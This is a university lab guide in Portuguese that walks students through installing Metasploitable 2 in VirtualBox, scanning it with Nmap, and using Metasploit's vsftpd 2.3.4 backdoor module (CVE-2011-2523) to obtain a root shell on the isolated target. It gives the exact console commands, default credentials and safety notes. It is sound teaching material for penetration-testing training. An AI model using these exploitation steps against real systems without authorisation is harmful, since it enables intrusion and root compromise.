# Laboratório 8: Metasploitable 2 no VirtualBox e Exploração Controlada

- **Instituição:** Universidade de Brasília (UnB)
- **Departamento:** Departamento de Engenharia Elétrica (ENE)
- **Grupo de pesquisa:** RAVENS (*Research Group on Advanced Vulnerabilities, Networks and Security*)
- **Professor responsável:** Prof. Dr. Laerte Peotta de Melo
- **Tema:** Instalação de um alvo intencionalmente vulnerável, varredura com Nmap e exploração do `vsftpd 2.3.4` com Metasploit

> **Pré-requisito:** Laboratório 7 (Kali Linux no VirtualBox). Atualizado em 12/09/2025, a partir de [How to install Metasploitable 2 in VirtualBox (GeeksforGeeks)](https://www.geeksforgeeks.org/linux-unix/how-to-install-metasploitable-2-in-virtualbox).

---

## 1. Objetivos

1. Instalar o Metasploitable 2 no VirtualBox a partir de um disco virtual existente.
2. Conectar o Kali e o alvo em uma rede isolada.
3. Identificar serviços e versões vulneráveis com o Nmap.
4. Explorar o *backdoor* do `vsftpd 2.3.4` com o Metasploit Framework e explicar a falha.

## 2. Fundamentação

O **Metasploitable 2** é uma versão intencionalmente vulnerável do Ubuntu, criada para treinar testes de intrusão e testar ferramentas de segurança. Funciona como máquina-alvo para descobrir e explorar vulnerabilidades em um ambiente controlado.

Ele é distribuído como arquivo ZIP com um disco virtual `.vmdk`, **não** como imagem ISO: não há instalador, e o disco é anexado à VM já com o sistema instalado.

A vulnerabilidade usada na demonstração é o *backdoor* inserido no código-fonte do `vsftpd 2.3.4` (CVE-2011-2523): um nome de usuário terminado em `:)` abre um *shell* na porta 6200. O Metasploit automatiza essa exploração.

## 3. Topologia e Pré-requisitos

| Máquina | Função | Rede |
|:--------|:-------|:-----|
| Kali Linux | Atacante | Host-Only ou rede interna |
| Metasploitable 2 | Alvo | Mesma rede Host-Only ou interna |

> **Segurança (obrigatório):** o Metasploitable 2 é vulnerável por projeto. Nunca o conecte em modo **Bridge** nem a uma rede com acesso à Internet ou a outros equipamentos. Use apenas **Host-Only** ou **Rede Interna**. Realize a exploração somente nesta VM de laboratório.

Os endereços IP dos exemplos (`192.168.10.5`) variam conforme a sua rede; use os obtidos no passo 4.7.

## 4. Roteiro Prático

### 4.1 Baixar e extrair o Metasploitable 2

Baixe o arquivo do [projeto no SourceForge](https://sourceforge.net/projects/metasploitable/files/Metasploitable2/) e extraia o ZIP. Ele contém um arquivo `.vmdk` (disco rígido virtual).

![Página de download do Metasploitable 2](https://media.geeksforgeeks.org/wp-content/uploads/20221115094635/image1.jpg)

### 4.2 Criar a máquina virtual

Com o arquivo extraído, abra o VirtualBox e clique em **New**.

![Tela inicial do VirtualBox com o botão New](https://media.geeksforgeeks.org/wp-content/uploads/20221115094755/image2.jpg)

Na janela seguinte, preencha:

| Campo | Valor |
|:------|:------|
| Nome | `Metasploitable2` |
| Caminho | padrão recomendado |
| Tipo | Linux |
| Versão | Other Linux (64-bit) |

![Janela de criação da máquina virtual](https://media.geeksforgeeks.org/wp-content/uploads/20221115095023/image3.jpg)

> Como o Metasploitable 2 não é um ISO, a VM não inicia a partir de instalador. Anexa-se o `.vmdk` existente como disco rígido, que já contém o sistema completo.

### 4.3 Definir a memória

Selecione a memória RAM da VM; o recomendado é **512 MB**.

![Seleção de memória RAM](https://media.geeksforgeeks.org/wp-content/uploads/20221115095717/image4.jpg)

### 4.4 Anexar o disco virtual existente

Escolha **Use an existing virtual hard disk file**, clique no ícone da pasta e selecione o `.vmdk` extraído do ZIP.

![Escolha do disco rígido virtual existente](https://media.geeksforgeeks.org/wp-content/uploads/20221115095742/image5.jpg)

![Seleção do arquivo vmdk](https://media.geeksforgeeks.org/wp-content/uploads/20221115095822/image6.jpg)

### 4.5 Concluir a criação e configurar a rede

Conclua o assistente; a instância `Metasploitable2` será criada.

![Máquina Metasploitable2 criada](https://media.geeksforgeeks.org/wp-content/uploads/20221115095857/image7.jpg)

Antes de iniciar, em **Settings > Network**, ajuste o adaptador para **Host-Only** (ou **Rede Interna**) e faça o mesmo na VM do Kali, para que ambas se enxerguem.

### 4.6 Iniciar e fazer login

Pressione **Start** e aguarde o carregamento.

![Metasploitable2 em inicialização](https://media.geeksforgeeks.org/wp-content/uploads/20221115095919/image8.jpg)

Quando solicitado, entre com as credenciais padrão:

```text
Login: msfadmin
Senha: msfadmin
```

![Tela de login do Metasploitable2](https://media.geeksforgeeks.org/wp-content/uploads/20221115095941/image9.jpg)

### 4.7 Executar o Kali e o alvo lado a lado e obter o IP do alvo

Inicie as duas VMs ao mesmo tempo, lado a lado, para acompanhar os efeitos em ambas.

![Kali e Metasploitable2 lado a lado](https://media.geeksforgeeks.org/wp-content/uploads/20221116005839/img1.jpg)

No terminal do **Metasploitable 2**, descubra o endereço IP do alvo:

```bash
# Mostra as interfaces e seus endereços; anote o inet addr da eth0
ifconfig
```

No exemplo, o alvo tem o IP `192.168.10.5`.

### 4.8 Varrer o alvo com o Nmap

No **Kali**, identifique os serviços e o sistema operacional do alvo:

```bash
# -sV detecta a versão dos serviços; -O detecta o sistema operacional
nmap -sV -O 192.168.10.5
```

![Resultado do Nmap no alvo](https://media.geeksforgeeks.org/wp-content/uploads/20221116010018/img3.jpg)

A saída lista muitos serviços desatualizados. Entre eles está o `vsftpd 2.3.4` (porta 21), que usaremos na exploração.

### 4.9 Iniciar o Metasploit e selecionar o exploit

```bash
# Inicia o console do Metasploit Framework
msfconsole
```

No console do Metasploit, selecione o módulo do *backdoor*:

```text
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > show options
```

![Opções do módulo vsftpd_234_backdoor](https://media.geeksforgeeks.org/wp-content/uploads/20221116010105/img4.jpg)

### 4.10 Definir o alvo e executar o exploit

```text
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOST 192.168.10.5
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit
```

`RHOST` é o endereço do alvo. Após o `exploit`, o Metasploit abre um *shell* de comando na máquina alvo.

![Shell obtido na máquina alvo](https://media.geeksforgeeks.org/wp-content/uploads/20221116010157/img6.jpg)

### 4.11 Validar o acesso

No *shell* obtido, confirme o acesso com comandos simples:

```bash
whoami
pwd
ls -l
```

O resultado `root` mostra acesso administrativo ao alvo. Observe o efeito nas duas VMs.

## 5. Verificação

#### 5.1 Alvo acessível a partir do Kali

```bash
ping -c 3 192.168.10.5
```

Devem chegar respostas; caso contrário, revise o tipo de rede dos dois adaptadores.

#### 5.2 Serviço vulnerável identificado

```bash
nmap -sV -p 21 192.168.10.5
```

A saída deve exibir `vsftpd 2.3.4`.

#### 5.3 Exploração bem-sucedida

No Metasploit, a mensagem `Command shell session ... opened` e o retorno `root` em `whoami` confirmam a exploração.

## 6. Segurança e Boas Práticas

- Mantenha o Metasploitable 2 isolado (Host-Only ou rede interna) e desligue-o ao terminar.
- Faça um *snapshot* antes da exploração para restaurar o alvo ao estado original.
- Realize testes de intrusão somente em ambientes próprios ou com autorização formal.
- Mitigação real: atualizar o `vsftpd`, baixar pacotes apenas de fontes com verificação de integridade e filtrar a porta 6200.

## 7. Questões e Entregáveis

1. Por que o Metasploitable 2 deve ficar em rede isolada?
2. Qual a diferença entre `-sV` e `-O` no Nmap?
3. Como funciona o *backdoor* do `vsftpd 2.3.4` e qual é o seu identificador CVE?
4. Que medidas de defesa impediriam essa exploração?

Entrega: relatório em **PDF**, com capturas de tela, respostas às questões e conclusões, individual, pela tarefa no Microsoft Teams, até as 23:59 do dia anterior à próxima aula.

---

[← Anterior](lab07.md) | [Índice Geral (README)](../README.md)
